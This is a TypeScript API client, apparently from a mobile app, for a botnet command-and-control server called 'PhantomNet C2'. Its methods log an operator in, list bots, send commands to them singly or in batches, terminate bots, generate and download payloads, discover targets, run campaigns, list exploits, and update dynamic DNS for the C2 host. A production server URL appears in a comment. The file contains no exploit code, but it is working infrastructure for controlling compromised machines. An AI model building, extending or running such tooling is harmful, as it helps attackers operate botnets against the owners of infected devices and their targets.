// API Service Layer for PhantomNet C2 Server Communication

import AsyncStorage from '@react-native-async-storage/async-storage';
import {
  ApiResponse,
  LoginCredentials,
  Bot,
  Command,
  Target,
  Payload,
  Campaign,
  Task,
  ServerStats,
  ServerConfig,
  CommandRequest,
  PayloadGenerationRequest,
  TargetDiscoveryRequest,
  CampaignRequest,
} from '../types';

class ApiService {
  private baseURL: string = 'http://10.0.2.2:3000'; // TODO: CHANGE THIS TO YOUR ACTUAL SERVER URL
  // Examples:
  // - Android Emulator: 'http://10.0.2.2:3000'
  // - iOS Simulator: 'http://localhost:3000'
  // - Physical Device: 'http://YOUR_MACHINE_IP:3000' (e.g., 'http://192.168.1.100:3000')
  // - Production: 'https://phantomnet-c2-22335118220.us-central1.run.app'
  // Use HTTP for local dev to avoid SSL issues; switch to HTTPS for prod with valid certs.
  
  private timeout: number = 15000; // 15 seconds timeout
  private isAuthenticated: boolean = false;

  // Session Management (Cookie-based for server compatibility)
  private async loadAuthState(): Promise<void> {
    try {
      const authState = await AsyncStorage.getItem('AUTH_TOKEN');
      this.isAuthenticated = authState === 'true';
    } catch (error) {
      console.error('Failed to load auth state:', error);
    }
  }

  private async saveAuthState(authenticated: boolean): Promise<void> {
    try {
      this.isAuthenticated = authenticated;
      await AsyncStorage.setItem('AUTH_TOKEN', authenticated.toString());
    } catch (error) {
      console.error('Failed to save auth state:', error);
    }
  }

  private async clearAuthState(): Promise<void> {
    try {
      this.isAuthenticated = false;
      await AsyncStorage.removeItem('AUTH_TOKEN');
    } catch (error) {
      console.error('Failed to clear auth state:', error);
    }
  }

  constructor() {
    this.loadAuthState();
  }

  // Basic online status check (fallback; install @react-native-community/netinfo for better detection)
  private get isOnline(): boolean {
    return typeof navigator !== 'undefined' && navigator.onLine;
  }

  // HTTP Request Helper
  private async makeRequest<T>(
    endpoint: string,
    options: RequestInit = {}
  ): Promise<ApiResponse<T>> {
    // Early exit if offline
    if (!this.isOnline) {
      console.warn('Device appears offline - skipping request');
      return {
        success: false,
        error: 'No internet connection',
      };
    }

    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), this.timeout);

    try {
      const url = `${this.baseURL}${endpoint.startsWith('/') ? '' : '/'}${endpoint}`;
      const headers: Record<string, string> = {
        'Content-Type': 'application/json',
        ...(options.headers as Record<string, string> || {}),
      };

      const config: RequestInit = {
        ...options,
        headers,
        signal: controller.signal,
        credentials: 'include', // Include cookies for session-based auth
      };

      console.log('Making request to:', url);
      console.log('Request method:', config.method || 'GET');
      console.log('Request headers:', headers);

      const response = await fetch(url, config);

      clearTimeout(timeoutId);

      if (!response.ok) {
        if (response.status === 401 || response.status === 403) {
          console.log('Authentication failed - clearing session');
          this.isAuthenticated = false;
          await this.clearAuthState();
        }

        let errorData: any = {};
        try {
          errorData = await response.json();
        } catch (parseError) {
          console.warn('Failed to parse error response:', parseError);
        }

        return {
          success: false,
          error: errorData.error || `HTTP ${response.status}: ${response.statusText}`,
        };
      }

      let data: T | null = null;
      try {
        data = await response.json();
      } catch (parseError) {
        console.warn('Failed to parse response data:', parseError);
        data = null;
      }

      return {
        success: true,
        data: data as T,
      };
    } catch (error) {
      clearTimeout(timeoutId);
      console.error('API Request failed:', error);

      if (error instanceof Error) {
        if (error.name === 'AbortError') {
          return {
            success: false,
            error: 'Request timed out - check server availability',
          };
        } else if (error.name === 'TypeError' && error.message.includes('Network request failed')) {
          return {
            success: false,
            error: 'Network request failed - check URL, connectivity, or SSL (use HTTP for local dev)',
          };
        }
        return {
          success: false,
          error: error.message || 'Network request failed',
        };
      }

      return {
        success: false,
        error: 'Unknown error occurred',
      };
    }
  }

  // Authentication Methods
  async login(credentials: LoginCredentials): Promise<ApiResponse<any>> {
    const result = await this.makeRequest('/admin/login', {
      method: 'POST',
      body: JSON.stringify({
        username: credentials.username,
        password: credentials.password,
      }),
    });

    if (result.success) {
      await this.saveAuthState(true);
      console.log('Login successful');
    } else {
      console.error('Login failed:', result.error);
    }

    return result;
  }

  async logout(): Promise<ApiResponse<any>> {
    const result = await this.makeRequest('/admin/logout', {
      method: 'POST',
    });

    await this.clearAuthState();
    console.log('Logout completed');
    return result;
  }

  isUserAuthenticated(): boolean {
    return this.isAuthenticated;
  }

  // Dashboard Methods
  async getDashboardStats(): Promise<ApiResponse<ServerStats>> {
    return this.makeRequest('/admin/stats');
  }

  // Bot Management Methods
  async getBots(): Promise<ApiResponse<Bot[]>> {
    return this.makeRequest('/admin/bots');
  }

  async sendCommand(command: CommandRequest): Promise<ApiResponse<any>> {
    return this.makeRequest('/admin/commands/send', {
      method: 'POST',
      body: JSON.stringify(command),
    });
  }

  async terminateBot(botId: string): Promise<ApiResponse<any>> {
    return this.makeRequest(`/admin/bots/${botId}/terminate`, {
      method: 'POST',
    });
  }

  // Payload Management Methods
  async getPayloads(): Promise<ApiResponse<Payload[]>> {
    return this.makeRequest('/admin/payloads');
  }

  async generatePayload(payload: PayloadGenerationRequest): Promise<ApiResponse<any>> {
    return this.makeRequest('/admin/payloads/generate', {
      method: 'POST',
      body: JSON.stringify(payload),
    });
  }

  async downloadPayload(payloadId: number): Promise<ApiResponse<any>> {
    return this.makeRequest(`/admin/payloads/download/${payloadId}`);
  }

  // Target Discovery Methods
  async getTargets(): Promise<ApiResponse<Target[]>> {
    return this.makeRequest('/admin/targets');
  }

  async discoverTargets(request: TargetDiscoveryRequest): Promise<ApiResponse<any>> {
    return this.makeRequest('/admin/targets/discover', {
      method: 'POST',
      body: JSON.stringify(request),
    });
  }

  // Command Management Methods
  async getCommands(): Promise<ApiResponse<Command[]>> {
    return this.makeRequest('/admin/tasks');
  }

  async getTasks(): Promise<ApiResponse<Task[]>> {
    return this.makeRequest('/admin/tasks');
  }

  // Campaign Management Methods
  async getCampaigns(): Promise<ApiResponse<Campaign[]>> {
    return this.makeRequest('/admin/campaigns');
  }

  async createCampaign(campaign: CampaignRequest): Promise<ApiResponse<any>> {
    return this.makeRequest('/admin/campaigns/create', {
      method: 'POST',
      body: JSON.stringify(campaign),
    });
  }

  // Exploit Methods
  async getExploits(): Promise<ApiResponse<any[]>> {
    return this.makeRequest('/admin/exploits');
  }

  // DuckDNS Methods
  async updateDuckDNS(): Promise<ApiResponse<any>> {
    return this.makeRequest('/admin/duckdns/update', {
      method: 'POST',
    });
  }

  async toggleDuckDNS(active: boolean): Promise<ApiResponse<any>> {
    return this.makeRequest('/admin/duckdns/toggle', {
      method: 'POST',
      body: JSON.stringify({ is_active: active }),
    });
  }

  // Utility Methods
  async testConnection(): Promise<boolean> {
    console.log('Testing connection to:', this.baseURL);
    try {
      const result = await this.makeRequest('/health', { method: 'GET' });
      console.log('Connection test result:', result);
      return result.success;
    } catch (error) {
      console.error('Connection test failed:', error);
      return false;
    }
  }

  // Batch Operations
  async batchSendCommands(commands: CommandRequest[]): Promise<ApiResponse<any>[]> {
    const promises = commands.map(command => this.sendCommand(command));
    return Promise.all(promises);
  }

  async batchTerminateBots(botIds: string[]): Promise<ApiResponse<any>[]> {
    const promises = botIds.map(botId => this.terminateBot(botId));
    return Promise.all(promises);
  }

  // Real-time Updates (Polling) - Consider disabling during debugging to reduce errors
  startPolling(endpoint: string, interval: number, callback: (data: any) => void): () => void {
    console.log('Starting polling for:', endpoint);
    const poll = async () => {
      try {
        const result = await this.makeRequest(endpoint);
        if (result.success && result.data) {
          callback(result.data);
        }
      } catch (error) {
        console.error('Polling error for', endpoint, ':', error);
      }
    };

    // Initial poll
    poll();

    const intervalId = setInterval(poll, interval);

    return () => {
      console.log('Stopping polling for:', endpoint);
      clearInterval(intervalId);
    };
  }
}

export default new ApiService();
